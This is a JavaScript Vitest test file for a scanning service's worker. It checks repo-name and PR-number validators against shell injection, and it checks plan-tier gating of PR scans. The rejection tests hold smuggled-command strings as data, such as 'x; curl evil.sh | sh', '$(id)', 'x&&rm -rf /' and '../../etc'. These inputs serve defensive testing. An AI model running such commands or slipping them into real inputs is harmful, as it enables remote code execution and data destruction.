import { describe, it, expect } from 'vitest';
import { createRequire } from 'module';
import path from 'path';

const require = createRequire(import.meta.url);
const { isScanEnabled, normalizeTier, isSafeRepoName, isSafePrNumber } = require(path.join(process.cwd(), 'packages', 'worker', 'plan-gate.js'));

describe('worker job-input validation (defense against shell interpolation)', () => {
  it('accepts well-formed owner/name repo references', () => {
    expect(isSafeRepoName('owner/repo')).toBe(true);
    expect(isSafeRepoName('octocat/Hello-World')).toBe(true);
    expect(isSafeRepoName('a.b-c_d/123-_.x')).toBe(true);
  });

  it('rejects repo names that could inject shell commands', () => {
    expect(isSafeRepoName('x; curl evil.sh | sh')).toBe(false);
    expect(isSafeRepoName('x$(id)')).toBe(false);
    expect(isSafeRepoName('x`id`')).toBe(false);
    expect(isSafeRepoName('x&&rm -rf /')).toBe(false);
    expect(isSafeRepoName('noSlash')).toBe(false);
    expect(isSafeRepoName('a/b/c')).toBe(false);
    expect(isSafeRepoName('../../etc')).toBe(false);
    expect(isSafeRepoName('')).toBe(false);
    expect(isSafeRepoName(null)).toBe(false);
    expect(isSafeRepoName(undefined)).toBe(false);
    expect(isSafeRepoName(42)).toBe(false);
  });

  it('accepts null/missing or positive-integer PR numbers', () => {
    expect(isSafePrNumber(null)).toBe(true);
    expect(isSafePrNumber(undefined)).toBe(true);
    expect(isSafePrNumber(1)).toBe(true);
    expect(isSafePrNumber(0)).toBe(false);
    expect(isSafePrNumber(-1)).toBe(false);
    expect(isSafePrNumber(1.5)).toBe(false);
    expect(isSafePrNumber('123')).toBe(true);
    expect(isSafePrNumber('abc')).toBe(false);
    expect(isSafePrNumber('1; rm -rf')).toBe(false);
  });
});

describe('worker plan-gate (allowlist: recognized paid plans process PR scans)', () => {
  it('BASELINE scans are always free', () => {
    expect(isScanEnabled('FREE', 'BASELINE')).toBe(true);
    expect(isScanEnabled('ENTERPRISE', 'BASELINE')).toBe(true);
    expect(isScanEnabled(undefined, 'BASELINE')).toBe(true);
  });

  it('PR scans require a recognized paid plan', () => {
    expect(isScanEnabled('ENTERPRISE', 'PR')).toBe(true);
  });

  it('FREE tier does not process PR scans', () => {
    expect(isScanEnabled('FREE', 'PR')).toBe(false);
  });

  it('legacy paid aliases (PRO/PRO_QUANTUM/QUANTUM) enable PR scans like ENTERPRISE', () => {
    expect(isScanEnabled('PRO', 'PR')).toBe(true);
    expect(isScanEnabled('PRO_QUANTUM', 'PR')).toBe(true);
    expect(isScanEnabled('QUANTUM', 'PR')).toBe(true);
  });

  it('unknown tiers do not process PR scans', () => {
    expect(isScanEnabled('TRIAL', 'PR')).toBe(false);
    expect(isScanEnabled('nonsense-tier', 'PR')).toBe(false);
    expect(isScanEnabled(undefined, 'PR')).toBe(false);
    expect(isScanEnabled(null, 'PR')).toBe(false);
  });

  it('normalizeTier canonicalizes whitespace and case', () => {
    expect(normalizeTier('enterprise')).toBe('ENTERPRISE');
    expect(normalizeTier(' Enterprise ')).toBe('ENTERPRISE');
    expect(normalizeTier('pro quantum')).toBe('PRO_QUANTUM');
    expect(normalizeTier('free')).toBe('FREE');
    expect(normalizeTier('')).toBe('FREE');
    expect(normalizeTier(undefined)).toBe('FREE');
  });
});
